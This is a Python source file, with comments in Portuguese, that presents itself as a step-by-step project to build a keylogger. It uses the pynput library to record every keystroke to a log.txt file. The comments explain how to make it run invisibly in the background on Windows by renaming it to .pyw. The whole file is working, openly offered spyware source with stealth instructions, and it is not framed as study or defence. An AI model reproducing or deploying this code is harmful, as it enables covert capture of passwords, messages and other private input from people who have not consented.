# Iremos desenvolver um Keylogger, uma aplicação que captura tudo que for digitatdo e armazenar em
# um arquivo .txt que ficara executando em segundo plano. 
# instale a biblioteca pynput no terminal do vs code pip install pynput
# Para rodar essa aplicação digite python .\keylogger.py na cli do VS para para parar feche
# o terminal. Para essa aplicação rodar em segundo plano no modo invisível digite
# ren .\keylogger.py .\keylogger.pyw   na hora de rodar o script (para windows) 
# Esse comando irá mudar a exetensão do arquivo para pyw, ou renomeie de .py para .pyw

from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.cmd,
    keyboard.Key.caps_lock,
}

def on_press(key):
    try:
        # se for uma tecla normal, (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)


    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f" [{key}] ")   
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()


